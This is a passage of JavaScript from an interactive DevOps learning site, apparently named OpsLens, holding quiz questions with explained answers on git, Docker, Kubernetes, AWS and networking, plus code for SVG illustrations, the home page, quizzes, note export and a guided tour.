monitoring:[["Which alert is the better one?",["CPU above 70% for 1 minute","Error rate above 5% for 5 minutes","Disk reads increased","Memory changed"],1,"Alert on a symptom users feel and sustain it long enough to avoid noise."],["What do logs give you that metrics usually do not?",["Detail about individual events","A smaller bill","Faster pages","Encryption"],0,"Metrics show that something is wrong. Logs explain the specific event."],["Which is one of the four golden signals?",["Colour","Saturation","Font size","Branch name"],1,"Latency, traffic, errors and saturation."]],
network:[["Which service turns shop.example.com into an IP address?",["DNS","DHCP","TLS","SSH"],0,"DNS maps names to IP addresses."],["Which port does HTTPS use by default?",["22","80","443","53"],2,"HTTPS uses TCP port 443. 80 is HTTP and 22 is SSH."],["A firewall silently drops a connection. What does the user usually see?",["A 404 page","A timeout","A certificate warning","A redirect"],1,"Dropped packets get no reply, so the client waits and times out."]],
git:[["Where does git add put your changes?",["Working directory","Staging area","Remote repository","Stash"],1,"git add copies the chosen changes into the staging area, ready for the next commit."],["Which command shares your local commits with the remote?",["git commit","git push","git add","git merge"],1,"git push uploads your local commits to the remote, for example GitHub."],["You pushed a bad commit. What is the safest way to undo it without rewriting shared history?",["git reset --hard","git revert","Delete the .git folder","git stash"],1,"git revert adds a new commit that undoes the old one, so history that others have stays intact."]],
docker:[["Why does a Dockerfile copy package.json before the rest of the source code?",["So the dependency layer stays cached when only code changes","Because Docker needs files in alphabetical order","To make the image half the size","To skip the build step"],0,"Layers are cached top to bottom. Dependencies change rarely, so putting them first lets Docker reuse them."],["What is the difference between an image and a container?",["An image runs, a container is a file","An image is a read-only template, a container is a running instance of it","They are the same thing","A container is stored in a registry, an image is not"],1,"You build an image once and can start many containers from it."],["Data written inside a container is lost when the container is removed. How do you keep it?",["Use a volume","Use a bigger image","Run it as root","Add more layers"],0,"A volume lives outside the container, so the data survives restarts and removal."]],
kubernetes:[["You ask for 3 replicas and one pod crashes. What does Kubernetes do?",["Waits for you to fix it","Starts a replacement pod to get back to 3","Deletes the Deployment","Stops the other two pods"],1,"Kubernetes keeps comparing desired state with reality and fixes the difference."],["Which part compares the desired state with the actual state?",["The control plane","The container registry","A volume","The image"],0,"Controllers in the control plane run this loop all the time."],["Why spread replicas across different nodes?",["One failed machine does not take the whole app down","To use more disk space","To make each pod faster","So you do not need a load balancer"],0,"If every replica is on one node, losing that node loses the app."]],
ec2:[["A security group is best described as...",["A virtual firewall around the instance listing allowed traffic","A backup of the instance","A type of disk","A pricing plan"],0,"By default all inbound traffic is denied. You add rules for what is allowed."],["You need SSH access from home. Which rule is safest?",["Port 22 from 0.0.0.0/0","Port 22 only from your own IP","Open all ports","Turn the firewall off"],1,"Limit SSH to the smallest source that needs it."],["Which pricing option suits a steady workload that runs all year?",["On-Demand only","Savings Plans or Reserved capacity","Spot for a database","The free tier"],1,"Committing to steady use gives a discount. Spot can be interrupted, so it suits flexible jobs."]],
s3:[["Which setting makes sure a bucket cannot be made public by mistake?",["Block Public Access","Versioning","A lifecycle rule","A storage class"],0,"Block Public Access overrides bucket and object permissions that would expose data."],["How should an app on EC2 get access to a bucket?",["Hard-code access keys in the code","Attach an IAM role to the instance","Make the bucket public","Email the keys to the team"],1,"Roles give temporary credentials, so there are no long-lived keys to leak."],["What does versioning protect you from?",["Accidental overwrites and deletes","Network outages","High bills","Slow downloads"],0,"Old versions are kept, so you can restore an object that was changed or deleted."]],
scaling:[["What does a load balancer do?",["Spreads requests across healthy servers","Stores the database","Compiles code","Encrypts disks"],0,"It is the front door that shares traffic out and skips unhealthy servers."],["Horizontal scaling means...",["Adding more servers","Making one server bigger","Clearing caches","Moving to another region"],0,"Vertical scaling makes one machine bigger. Horizontal adds more machines."],["One of three servers fails its health check. The load balancer...",["Stops sending it traffic","Sends it all the traffic","Shuts down the others","Reboots the users"],0,"Health checks let it route around failures so users do not notice."]],
pipeline:[["A test fails in the pipeline. What should happen?",["The pipeline stops and nothing is deployed","It deploys anyway","It deletes the repository","It skips tests next time"],0,"A failed stage is a gate. Bad code must not move on."],["What is a canary release?",["Send a small share of traffic to the new version first","Deploy to every user at once","Deploy only at night","Roll back every release"],0,"If the canary looks healthy, the rollout continues. If not, you roll back with little impact."],["Why run CI on every commit?",["Catch problems early while the change is small","To use more servers","To avoid code review","To make builds slower"],0,"Small changes are easy to understand and fix."]]
};
function lessonDone(){return lsGet('done',{})}
/* ----- landing ----- */
/* ---------- clay hero scene ---------- */
function uiPanel(kind){
  var o='<rect x="1" y="1" width="98" height="58" rx="6" fill="#fff" stroke="#dfe3e8" stroke-width="1.2"/>',i;
  var og='#ff8a1f',gr='#d3d8de',ln='#e6e9ed';
  if(kind==='dash'){
    o+='<rect x="4" y="5" width="15" height="50" rx="4" fill="#f3f5f7"/>';
    for(i=0;i<4;i++)o+='<circle cx="11.5" cy="'+(12+i*8)+'" r="2.1" fill="'+gr+'"/>';
    o+='<rect x="6" y="38" width="11" height="5" rx="2.5" fill="'+og+'"/>';
    o+='<rect x="23" y="5" width="34" height="24" rx="4" fill="#f6f7f9"/><circle cx="40" cy="17" r="8" fill="none" stroke="'+gr+'" stroke-width="4"/><path d="M40 9a8 8 0 0 1 7.6 5.5" fill="none" stroke="'+og+'" stroke-width="4" stroke-linecap="round"/>';
    o+='<rect x="60" y="5" width="36" height="24" rx="4" fill="#f6f7f9"/><path d="M63 24l7-6 6 3 8-8 8 4" fill="none" stroke="'+og+'" stroke-width="1.8" stroke-linejoin="round" stroke-linecap="round"/>';
    o+='<rect x="23" y="33" width="73" height="22" rx="4" fill="#f6f7f9"/>';
    [8,14,10,18,12,16].forEach(function(h,k){o+='<rect x="'+(30+k*10)+'" y="'+(51-h)+'" width="5" height="'+h+'" rx="1.4" fill="'+(k%2?og:gr)+'"/>'});
  }else if(kind==='cards'){
    for(i=0;i<8;i++){var cx=6+(i%4)*23,cy=6+Math.floor(i/4)*26,hi=(i===5);
      o+='<rect x="'+cx+'" y="'+cy+'" width="20" height="23" rx="4" fill="'+(hi?'#fff6ec':'#f6f7f9')+'" stroke="'+(hi?og:ln)+'" stroke-width="'+(hi?1.4:1)+'"/><circle cx="'+(cx+10)+'" cy="'+(cy+8)+'" r="4" fill="'+(hi?og:gr)+'"/><rect x="'+(cx+4)+'" y="'+(cy+15)+'" width="12" height="2.4" rx="1.2" fill="'+gr+'"/>'}
  }else if(kind==='flow'){
    o+='<path d="M10 14h80" stroke="'+gr+'" stroke-width="1.6"/>';
    [10,28,46,64,82].forEach(function(x,k){o+='<circle cx="'+x+'" cy="14" r="'+(k===2?5.5:4)+'" fill="'+(k===2||k===4?og:'#fff')+'" stroke="'+(k===2||k===4?og:gr)+'" stroke-width="1.6"/>'});
    o+='<rect x="8" y="28" width="38" height="24" rx="5" fill="#f6f7f9" stroke="'+ln+'"/><rect x="54" y="28" width="38" height="24" rx="5" fill="#f6f7f9" stroke="'+ln+'"/><circle cx="20" cy="40" r="5" fill="'+og+'"/><rect x="29" y="36" width="12" height="3" rx="1.5" fill="'+gr+'"/><rect x="29" y="42" width="9" height="3" rx="1.5" fill="'+gr+'"/><rect x="62" y="36" width="24" height="3" rx="1.5" fill="'+gr+'"/><rect x="62" y="42" width="16" height="3" rx="1.5" fill="'+og+'"/>';
  }else{
    for(i=0;i<4;i++){var y=8+i*13;o+='<circle cx="12" cy="'+(y+3)+'" r="3.2" fill="'+(i<2?og:'#fff')+'" stroke="'+(i<2?og:gr)+'" stroke-width="1.4"/><rect x="21" y="'+y+'" width="'+(52-i*6)+'" height="3" rx="1.5" fill="'+gr+'"/><rect x="21" y="'+(y+6)+'" width="'+(30-i*3)+'" height="3" rx="1.5" fill="'+(i<2?og:ln)+'"/>'}
  }
  return o;
}
function vpanel(x0,y0,z0,len,hgt,axis,kind,tilt){
  var o,m,sh;
  if(axis==='x'){o=P(x0,y0,z0+hgt);m=[IW*len/100,IH*len/100,0,hgt/60,o[0],o[1]]}
  else{o=P(x0,y0+len,z0+hgt);m=[IW*len/100,-IH*len/100,0,hgt/60,o[0],o[1]]}
  sh='<g transform="translate(6,5)" opacity=".16"><g transform="matrix('+m.map(function(v){return v.toFixed(3)}).join(',')+')"><rect width="100" height="60" rx="6" fill="#3a4658"/></g></g>';
  return sh+'<g transform="matrix('+m.map(function(v){return v.toFixed(3)}).join(',')+')">'+uiPanel(kind)+'</g>';
}
function clayDisc(cx,cy,rx,ry,h,top,side){
  return '<ellipse cx="'+cx+'" cy="'+(cy+h+8)+'" rx="'+(rx*1.02)+'" ry="'+(ry*1.05)+'" fill="#3a4658" opacity=".22" filter="url(#bl7)"/>'+
   '<path d="M'+(cx-rx)+','+cy+' v'+h+' a'+rx+','+ry+' 0 0 0 '+(2*rx)+',0 v-'+h+'z" fill="'+side+'"/>'+
   '<ellipse cx="'+cx+'" cy="'+cy+'" rx="'+rx+'" ry="'+ry+'" fill="'+top+'" stroke="#fff" stroke-width="1.2"/>';
}
function slabC(x,y,w,d,act){
  var g=ibox(x+.13,y+.13,3,w-.26,d-.26,5,'metal',{round:1,rw:6}),a=P(x,y+d,1),b=P(x+w,y+d,1),c=P(x+w,y,1);
  var dp='M'+a[0].toFixed(1)+','+a[1].toFixed(1)+' L'+b[0].toFixed(1)+','+b[1].toFixed(1)+' L'+c[0].toFixed(1)+','+c[1].toFixed(1);
  return g+(act?'<path d="'+dp+'" fill="none" stroke="#ff8a1f" stroke-width="6" opacity=".45" filter="url(#bl3)" class="gp2"/>':'')+'<path d="'+dp+'" fill="none" stroke="'+(act?'#ff8a1f':'#d5dae0')+'" stroke-width="2.2" stroke-linecap="round"/>';
}
function robotArm(x,y){
  var g=ibox(x,y,5,1.2,1.2,6,'metal'),p=P(x+.6,y+.6,11);
  g+='<ellipse cx="'+p[0]+'" cy="'+p[1]+'" rx="10" ry="5" fill="none" stroke="#ff8a1f" stroke-width="2.2"/>';
  g+=ibox(x+.3,y+.3,11,.6,.6,26,'metal');
  var q=P(x+.6,y+.6,37);g+='<circle cx="'+q[0]+'" cy="'+q[1]+'" r="5" fill="#fff" stroke="#cfd6dd"/><circle cx="'+q[0]+'" cy="'+q[1]+'" r="2" fill="#ff8a1f"/>';
  g+=ibox(x+.3,y-1.6,34,.6,2.2,5,'metal');
  var r=P(x+.6,y-1.6,34);g+='<path d="M'+(r[0]-4)+','+(r[1]+2)+' l0,9 M'+(r[0]+4)+','+(r[1]+2)+' l0,9" stroke="#b4bcc6" stroke-width="2.4" stroke-linecap="round"/>';
  return g;
}
function robotMascot(sx,sy){
  return '<ellipse cx="'+sx+'" cy="'+(sy+34)+'" rx="24" ry="9" fill="#3a4658" opacity=".2" filter="url(#bl3)"/>'+
   '<ellipse cx="'+sx+'" cy="'+(sy+30)+'" rx="22" ry="9" fill="#fff" stroke="#e1e5ea"/><ellipse cx="'+sx+'" cy="'+(sy+30)+'" rx="17" ry="6.5" fill="none" stroke="#ff8a1f" stroke-width="2"/>'+
   '<ellipse cx="'+sx+'" cy="'+(sy+18)+'" rx="11" ry="12" fill="#fff" stroke="#e1e5ea"/>'+
   '<rect x="'+(sx-17)+'" y="'+(sy-16)+'" width="34" height="27" rx="12" fill="#fff" stroke="#e1e5ea"/><rect x="'+(sx-13)+'" y="'+(sy-11)+'" width="26" height="16" rx="8" fill="#2a2f37"/>'+
   '<ellipse cx="'+(sx-5)+'" cy="'+(sy-3)+'" rx="2.6" ry="3.4" fill="#ff8a1f"/><ellipse cx="'+(sx+5)+'" cy="'+(sy-3)+'" rx="2.6" ry="3.4" fill="#ff8a1f"/>'+
   '<circle cx="'+(sx-19)+'" cy="'+(sy-3)+'" r="3.5" fill="#fff" stroke="#e1e5ea"/><circle cx="'+(sx+19)+'" cy="'+(sy-3)+'" r="3.5" fill="#fff" stroke="#e1e5ea"/>';
}
function heroClay(){
  var sv=IOY,sx=IOX,s='',q=Qnew(),hub,i;
  IOX=300;IOY=40;
  hub=P(4.8,4.8,5);
  s+='<ellipse cx="300" cy="230" rx="250" ry="125" fill="url(#amb)"/>';
  /* spokes */
  var sp=[[[4.8,4.8],[1.8,4.8],[1.8,6.8]],[[4.8,4.8],[7.4,4.8],[7.4,2.6]],[[4.8,4.8],[4.8,8.8],[2.6,8.8]],[[4.8,4.8],[4.8,9.4],[6.6,9.4]],[[4.8,4.8],[9.4,4.8],[9.4,7.6]]];
  sp.forEach(function(a){s+=pipe(a,'flow',2)});
  /* platforms (depth sorted) */
  Qadd(q,1,5.2,slabC(0.4,5,3.2,3,true)+vpanel(0.9,5.5,6,1.8,44,'x','list')+ibox(2.3,6.6,6,.9,.9,8,'metal')+ibox(1.2,6.9,6,.8,.8,6,'metal'));
  Qadd(q,7,1,slabC(6.4,0.6,3.2,3,true)+'<g class="fl" style="animation-delay:-2s">'+vpanel(6.7,2.9,6,2.4,48,'y','cards')+'</g>');
  Qadd(q,1,8,slabC(0.6,8,3.6,3.2,true)+vpanel(1.0,8.6,6,1.9,34,'x','dash')+ibox(1,9.6,6,2.1,1.3,2,'metal'));
  Qadd(q,5,9,slabC(5,8.6,3.2,3,true)+ibox(5.7,9.3,6,1.5,1.5,6,'metal')+ibox(6.2,9.6,12,.9,.9,16,'metal',{glow:'#ff8a1f'}));
  Qadd(q,9,8,slabC(8.6,7.2,3.6,3.2,true)+'<g class="fl" style="animation-delay:-3.5s">'+vpanel(8.9,7.4,6,2.6,38,'y','dash')+'</g>'+robotArm(10.6,9.4));
  s+=Qflush(q);
  sp.forEach(function(a,k){s+=packet(pipeD(a,2),3.2+k*.5,k*.7,'c-req')});
  /* hub */
  s+=clayDisc(hub[0],hub[1]-6,70,35,14,'#ffffff','#e3e7ec')+clayDisc(hub[0],hub[1]-8,44,22,6,'#e2e6ea','#cfd5db');
  var hy=hub[1]-16;
  s+='<ellipse cx="'+hub[0]+'" cy="'+(hy+1)+'" rx="44" ry="22" fill="none" stroke="#ff8a1f" stroke-width="3" opacity=".4" filter="url(#bl3)"/><ellipse cx="'+hub[0]+'" cy="'+(hy+1)+'" rx="44" ry="22" fill="none" stroke="#ff8a1f" stroke-width="1.6" class="pl"/>';
  s+='<g transform="translate('+(hub[0]-17)+','+(hy-14)+')"><path d="M17 6L6 24h22z" fill="none" stroke="#ff8a1f" stroke-width="2.4" stroke-linejoin="round"/><circle cx="17" cy="6" r="4.2" fill="#fff" stroke="#ff8a1f" stroke-width="2.2"/><circle cx="6" cy="24" r="4.2" fill="#fff" stroke="#ff8a1f" stroke-width="2.2"/><circle cx="28" cy="24" r="4.2" fill="#fff" stroke="#ff8a1f" stroke-width="2.2"/></g>';
  /* pole + floating panels */
  s+='<path d="M'+hub[0]+','+(hy-6)+' V'+(hy-70)+'" stroke="#ff8a1f" stroke-opacity=".7" stroke-width="2"/>';
  s+='<g class="fl">'+vpanel(3.2,3.6,78,3.6,70,'x','flow')+'</g>';
  s+='<g class="fl" style="animation-delay:-1s">'+robotMascot(hub[0]-170,hub[1]+66)+'</g>';
  IOX=sx;IOY=sv;
  return '<svg viewBox="30 -40 560 410" role="img" aria-label="Illustration: a connected platform of servers, dashboards and automation around a central hub">'+s+'</svg>';
}

function heroArt(){return heroClay()}
function heroArtOld(){
  var s,q,saveY=IOY;IOY=58;q=Qnew();
  Qadd(q,0,0,plat(0,0,3,3,'ok')+rack(0.8,0.8,'ok',{h:40}));
  Qadd(q,5,0,plat(5,0,3,3,'run')+rack(5.8,0.8,'ok',{h:40}));
  Qadd(q,2.6,4,plat(2.6,4,3,3,'ok')+ibox(3.4,4.8,5,1.4,1.4,26,'blue',{glow:'#3f8fd0'}));
  var p1=[[1.5,3],[1.5,5.5],[2.6,5.5]],p2=[[6.5,3],[6.5,5.5],[5.6,5.5]];
  s=isoDefs()+isoFloor()+pipe(p1,'flow')+pipe(p2,'flow')+Qflush(q);
  [0,1.3].forEach(function(b){s+=packet(pipeD(p1),2.6,b,'c-req')+packet(pipeD(p2),2.6,b+.6,'c-res')});
  IOY=saveY;
  return '<svg viewBox="100 10 440 270" role="img" aria-label="Illustration: servers behind a load balancer">'+s+'</svg>';
}
function secCard(at,icon,tag,name,blurb,meta,pr){
  return '<button class="scard" type="button" '+at+'><span class="sh"><span class="sico">'+icSvg(icon,30)+'</span><span><span class="st">'+esc(tag)+'</span><span class="sn">'+esc(name)+'</span></span></span><span class="sp">'+esc(blurb)+'</span><span class="smeta"><span>'+esc(meta)+'</span><span>'+(pr?pr[0]+'/'+pr[1]+' →':'Open →')+'</span></span>'+(pr?'<span class="pb"><i style="width:'+Math.round(pr[0]/pr[1]*100)+'%"></i></span>':'')+'</button>';
}
function renderHome(){
  var rs=lsGet('resume',null),rl=rs&&lessonById(rs.id),dn=lessonDone(),tot=0;LESSONS.forEach(function(L){tot+=L.steps.length});
  var cta=rl?'<button class="btn go" type="button" data-resume="1"><span>Continue: '+esc(rl.name)+' · step '+(rs.idx+1)+'</span><span aria-hidden="true">→</span></button>':'<button class="btn go" type="button" data-lesson="git"><span>Start learning</span><span aria-hidden="true">→</span></button>';
  var learn=SECT.filter(function(s){return s.kind==='lesson'||s.kind==='aws'||s.kind==='lnx'}).map(function(s){
    var pr=secProg(s),blurb,meta,at;
    if(s.kind==='lesson'){var L=lessonById(s.lesson);blurb=L.blurb;meta=L.steps.length+' steps'+(dn[L.id]!=null?' · quiz '+dn[L.id]+'/3':'');at='data-lesson="'+s.lesson+'"'}
    else if(s.kind==='lnx'){blurb='Linux for DevOps and security: basics, commands, troubleshooting and hardening. Short guides with command tables.';meta=LNX.length+' guides';at='data-mlnxo="1"'}
    else{blurb='Hands-on EC2 and S3 lessons, plus guides to '+svcGuides().length+' more services such as Lambda, EKS and DynamoDB.';meta='2 lessons · '+svcGuides().length+' guides';at='data-maws="1"'}
    return secCard(at,s.icon,s.tag,secName(s),blurb,meta,pr);
  }).join('');
  var prac=[secCard('data-game="1"','firewall','Play','Incident Room','An on-call game. Read the alert, pick your first move and beat the clock.','Best '+lsGet('best',0),null),
    secCard('data-lab="1"','gear','Practice','Build Lab','Design your own infrastructure, send traffic through it and see what it costs.','5 goals',null),
    secCard('data-gp="1"','commit','Practice','Git Practice','A safe practice repo. Type real git commands and watch the commit graph change.','6 missions',null)].join('');
  $('#home').innerHTML='<div class="hero"><div class="hero-l"><span class="eyebrow">Interactive DevOps study lab</span><h1>Learn DevOps by watching it work</h1><p>Animated 3D diagrams, hands-on labs and short quizzes for Git, Docker, Kubernetes and AWS. Free, in your browser, no sign-up.</p><div class="hero-cta">'+cta+'<button class="btn" type="button" data-tour="1">Take the tour</button></div>'+
    '<ul class="hero-stats"><li><b>'+LESSONS.length+'</b> lessons</li><li><b>'+tot+'</b> steps</li><li><b>'+(svcGuides().length+LNX.length)+'</b> guides</li><li><b>3</b> practice labs</li></ul></div><div class="hero-r">'+heroArt()+'</div></div>'+
    '<h2 class="hh">Learn</h2>'+(function(){var k=Object.keys(dn).length,pf=0;Object.keys(dn).forEach(function(x){if(dn[x]===3)pf++});return '<div class="hprog" aria-label="Quiz progress"><div class="hbar"><i style="width:'+Math.round(k/LESSONS.length*100)+'%"></i></div><span>'+k+' of '+LESSONS.length+' quizzes done'+(pf?' · '+pf+' perfect':'')+'</span></div>'})()+'<div class="sgrid">'+learn+'</div><h2 class="hh">Practice</h2><div class="sgrid">'+prac+'</div>'+
    '<h2 class="hh">How it works</h2><div class="how"><div><b>1 · Watch</b><p>Every step has an animated 3D diagram showing what really happens, with plain-language labels.</p></div><div><b>2 · Try</b><p>Use the controls, break things, and build your own setups in the practice labs.</p></div><div><b>3 · Check</b><p>Finish each lesson with a short quiz, then download your notes.</p></div></div>';
}
function countUp(){
  if(reduce)return;
  [].forEach.call(document.querySelectorAll('.hero-stats b'),function(b){var n=parseInt(b.textContent,10),t0=null;if(!n)return;
    function f(t){if(!t0)t0=t;var k=Math.min(1,(t-t0)/900),e=1-Math.pow(1-k,3);b.textContent=Math.round(n*e);if(k<1)requestAnimationFrame(f)}
    b.textContent='0';requestAnimationFrame(f)});
}
document.addEventListener('pointermove',function(e){
  if(reduce||e.pointerType==='touch')return;
  var c=e.target.closest&&e.target.closest('.scard');
  if(!c)return;var r=c.getBoundingClientRect(),x=(e.clientX-r.left)/r.width-.5,y=(e.clientY-r.top)/r.height-.5;
  c.style.setProperty('--rx',(-y*7).toFixed(2)+'deg');c.style.setProperty('--ry',(x*9).toFixed(2)+'deg');
});
document.addEventListener('pointerout',function(e){var c=e.target.closest&&e.target.closest('.scard');if(c&&!c.contains(e.relatedTarget)){c.style.setProperty('--rx','0deg');c.style.setProperty('--ry','0deg')}});
function showHome(fromH){
  clearTimers();hideGame();hmOn=true;$('.app').classList.add('hm');
  if(!cur)cur=LESSONS[0];
  renderStatic();renderHome();countUp();
  if(!fromH){try{history.replaceState(null,'','#home')}catch(e){location.hash='home'}}
  try{window.scrollTo(0,0)}catch(e){}
  if(!lsGet('tour',0))setTimeout(function(){if(hmOn)tourOpen()},500);
}
function hideHome(){if(!hmOn)return;hmOn=false;$('.app').classList.remove('hm')}
/* ----- quick check ----- */
function startQuiz(){qzOn=true;QZ={id:cur.id,i:0,score:0,sel:null,done:false,miss:[]};renderCard();var c=$('#card');if(c&&c.scrollIntoView&&window.innerWidth<1100)c.scrollIntoView({behavior:'smooth',block:'start'})}
function renderQuizCard(){
  var q=QUIZ[QZ.id],n=q.length,L=lessonById(QZ.id),h;
  if(QZ.done){
    var li=LESSONS.indexOf(L),nl=LESSONS[li+1],sv=(seen[L.id]||[]).length;
    $('#card').innerHTML='<div class="top"><span>LESSON COMPLETE</span><span class="chipTag">QUIZ '+QZ.score+'/'+n+'</span></div><h2>'+esc(L.name)+' done</h2><p>You scored <b>'+QZ.score+' of '+n+'</b> on the quick check and visited '+sv+' of '+L.steps.length+' steps. '+(QZ.score===n?'Perfect.':'Review any step from the list below the diagram, then retake it.')+'</p>'+
     (QZ.miss&&QZ.miss.length?'<div class="idea"><b>Review what you missed</b>'+QZ.miss.map(function(i){var x=q[i];return '<p><b>'+esc(x[0])+'</b><br>Answer: '+esc(x[1][x[2]])+'. '+esc(x[3])+'</p>'}).join('')+'</div>':'')+'<div class="nav done"><button class="btn go" type="button" id="qnextL"><span>'+(nl?'Next lesson: '+esc(nl.name):'Back to the home page')+'</span><span aria-hidden="true">→</span></button></div>'+
     '<div class="lrow"><button class="btn" type="button" data-notes="md">Download notes</button><button class="btn" type="button" data-notes="print">Print or save as PDF</button><button class="btn" type="button" id="qretry">Retake quiz</button></div>';
    return;
  }
  var cq=q[QZ.i],ans=QZ.sel!=null;
  h='<div class="top"><span>QUICK CHECK · '+(QZ.i+1)+' / '+n+'</span><span class="chipTag">'+esc(L.name)+'</span></div><h2>'+esc(cq[0])+'</h2><div class="qopts" role="group" aria-label="Answers">'+cq[1].map(function(o,k){
    var cls='btn qopt'+(ans?(k===cq[2]?' ok':(k===QZ.sel?' bad':'')):'');
    return '<button class="'+cls+'" type="button" data-qopt="'+k+'"'+(ans?' disabled':'')+'>'+esc(o)+'</button>'}).join('')+'</div>';
  if(ans)h+='<div class="idea"><b>'+(QZ.sel===cq[2]?'Correct':'Not quite')+'</b>'+esc(cq[3])+'</div>';
  h+='<div class="nav"><button class="btn" type="button" id="qback">← Back to the lesson</button>'+(ans?'<button class="btn go" type="button" id="qnext"><span>'+(QZ.i===n-1?'See my result':'Next question')+'</span><span aria-hidden="true">→</span></button>':'')+'</div>';
  $('#card').innerHTML=h;
}
/* ----- notes ----- */
function notesMD(L){
  var o=['# '+L.name+' — study notes','','> '+L.blurb,'','## What you are looking at',''];
  (L.parts||[]).forEach(function(p){o.push('- **'+p[2]+'**: '+p[3])});
  o.push('','## Steps','');
  L.steps.forEach(function(s,i){o.push('### '+(i+1)+'. '+s.title+' ('+s.tag+')','',s.text,'','> Key idea: '+s.idea,'')});
  var q=QUIZ[L.id]||[];if(q.length){o.push('## Quick check','');q.forEach(function(x,i){o.push((i+1)+'. '+x[0],'   - Answer: **'+x[1][x[2]]+'**. '+x[3])})}
  o.push('','---','Made with OpsLens.');return o.join('\n');
}
function notesHTML(L){
  var h='<h1>'+esc(L.name)+' — study notes</h1><p><em>'+esc(L.blurb)+'</em></p><h2>What you are looking at</h2><ul>'+(L.parts||[]).map(function(p){return '<li><b>'+esc(p[2])+'</b>: '+esc(p[3])+'</li>'}).join('')+'</ul><h2>Steps</h2>';
  L.steps.forEach(function(s,i){h+='<h3>'+(i+1)+'. '+esc(s.title)+' <small>('+esc(s.tag)+')</small></h3><p>'+esc(s.text)+'</p><blockquote><b>Key idea:</b> '+esc(s.idea)+'</blockquote>'});
  var q=QUIZ[L.id]||[];if(q.length){h+='<h2>Quick check</h2><ol>'+q.map(function(x){return '<li>'+esc(x[0])+'<br><b>Answer: '+esc(x[1][x[2]])+'.</b> '+esc(x[3])+'</li>'}).join('')+'</ol>'}
  return h+'<p class="pf">Made with OpsLens.</p>';
}
function notesDownload(L){
  try{var b=new Blob([notesMD(L)],{type:'text/markdown'}),u=URL.createObjectURL(b),a=document.createElement('a');a.href=u;a.download=L.id+'-notes.md';document.body.appendChild(a);a.click();a.remove();setTimeout(function(){URL.revokeObjectURL(u)},2000)}catch(e){}
}
function notesPrint(L){$('#printdoc').innerHTML=notesHTML(L);try{window.print()}catch(e){}}
/* ----- tour ----- */
var TOUR=[["Welcome to OpsLens","Thirty-seven interactive lessons, three practice labs and 24 AWS guides. Everything runs in your browser, and your progress is saved there."],["Pick a lesson","The tabs at the top open a lesson. Each one has an animated 3D diagram, short step cards, and a quick check at the end."],["Practice what you learn","The Practice menu has the Incident Room game, the Build Lab for designing your own infrastructure, and a Git Practice terminal."],["Find anything fast","The Sections button opens a window listing every lesson, step and AWS guide, with your progress."]];
function tourOpen(){
  var t=$('#tour');if(!t){t=document.createElement('div');t.id='tour';t.className='mdl';t.setAttribute('role','dialog');t.setAttribute('aria-modal','true');t.setAttribute('aria-labelledby','tourT');$('.app').appendChild(t)}
  tourI=0;t.hidden=false;tourRender();
}
function tourRender(){
  var s=TOUR[tourI],last=tourI===TOUR.length-1;
  $('#tour').innerHTML='<div class="tour-win"><span class="eyebrow">'+(tourI+1)+' of '+TOUR.length+'</span><h2 id="tourT">'+esc(s[0])+'</h2><p>'+esc(s[1])+'</p><div class="tour-dots">'+TOUR.map(function(x,i){return '<i class="'+(i===tourI?'on':'')+'"></i>'}).join('')+'</div><div class="lrow"><button class="btn go" type="button" id="tourNext"><span>'+(last?'Start learning':'Next')+'</span><span aria-hidden="true">→</span></button>'+(tourI?'<button class="btn" type="button" id="tourBack">Back</button>':'')+'<button class="btn" type="button" id="tourSkip">'+(last?'Close':'Skip')+'</button></div></div>';
  $('#tourNext').focus();
}
function tourClose(){var t=$('#tour');if(t)t.hidden=true;lsSet('tour',1)}
document.addEventListener('click',function(e){
  var t=e.target.closest?e.target.closest('button,.brand'):null;if(!t)return;
  if(t.classList.contains('brand')){nav('#home');return}
  var d=t.dataset;
  if(d.resume){var r=lsGet('resume',null);if(r)pick(r.id,r.idx);return}
  if(d.maws){mOpen();MS='aws';MSVC=null;mRender();return}
  if(d.mlnxo){mOpen();MS='lnx';MSVC=null;mRender();return}
  if(d.tour){tourOpen();return}
  if(d.qopt!=null&&QZ&&QZ.sel==null){var k=parseInt(d.qopt,10);QZ.sel=k;if(k===QUIZ[QZ.id][QZ.i][2])QZ.score++;else QZ.miss.push(QZ.i);renderCard();return}
  if(t.id==='qnext'){if(QZ.i===QUIZ[QZ.id].length-1){QZ.done=true;var dn=lessonDone();dn[QZ.id]=QZ.score;lsSet('done',dn)}else{QZ.i++;QZ.sel=null}renderCard();return}
  if(t.id==='qback'){qzOn=false;go(cur.steps.length-1);return}
  if(t.id==='qretry'){startQuiz();return}
  if(t.id==='qnextL'){var li=LESSONS.indexOf(cur),nl=LESSONS[li+1];qzOn=false;if(nl)pick(nl.id,0);else nav('#home');return}
  if(d.notes){if(d.notes==='md')notesDownload(cur);else notesPrint(cur);return}
  if(t.id==='tourNext'){if(tourI===TOUR.length-1){tourClose();pick('git',0)}else{tourI++;tourRender()}return}
  if(t.id==='tourBack'){tourI--;tourRender();return}
  if(t.id==='tourSkip'){tourClose();return}
  if(t.id==='themeBtn'){var cu=document.documentElement.getAttribute('data-theme')==='dark'?'light':'dark';if(cu==='dark')document.documentElement.setAttribute('data-theme','dark');else document.documentElement.removeAttribute('data-theme');lsSet('theme',cu);isoTheme();if(hmOn)renderHome();else if(!labOn&&!gpOn&&!gameOn)renderStage();return}
  if(t.id==='contBtn'){var r2=lsGet('resume',null);if(r2)pick(r2.id,r2.idx);return}
});
document.addEventListener('keydown',function(e){
  var t=$('#tour');if(t&&!t.hidden&&e.key==='Escape'){e.stopPropagation();tourClose()}
  if(e.key==='Enter'&&e.target&&e.target.classList&&e.target.classList.contains('brand'))nav('#home');
},true);

window.addEventListener('hashchange',fromHash);
fromHash();
/* ===== plus features ===== */
var PRE={python:"The Bash and Linux lessons help.",labs:"Finish the lessons for each stage first, then do its lab.",arch:"The Scaling and Networking lessons help.",devsecops:"The IAM, Docker and CI/CD lessons help.",sre:"The Observability and Monitoring lessons help.",observe:"The Monitoring lesson helps.",deploy:"The CI/CD and Kubernetes lessons help.",ansible:"The Linux basics and SSH help.",actions:"The CI/CD pipeline lesson and Git help.",cloud:"The Networking lesson helps.",k8sprod:"The Kubernetes lesson helps.",compose:"The Docker lesson helps.",devops:"No prior knowledge needed. Start here.",bash:"Basic Linux commands and the permissions lesson (chmod) help.",attack:"The Logs, Incident response and Linux lessons help.",owasp:"The Logs lesson and the Network lesson (HTTP) help.",hardening:"Permissions, accounts and SSH basics from the Linux lessons help.",netsec:"Basic Linux commands and the IP and ports ideas from the Network lesson help.",git:'No prerequisites.',docker:'Basic command line.',kubernetes:'Docker lesson first.',ec2:'Networking basics help.',s3:'EC2 lesson helps.',scaling:'No 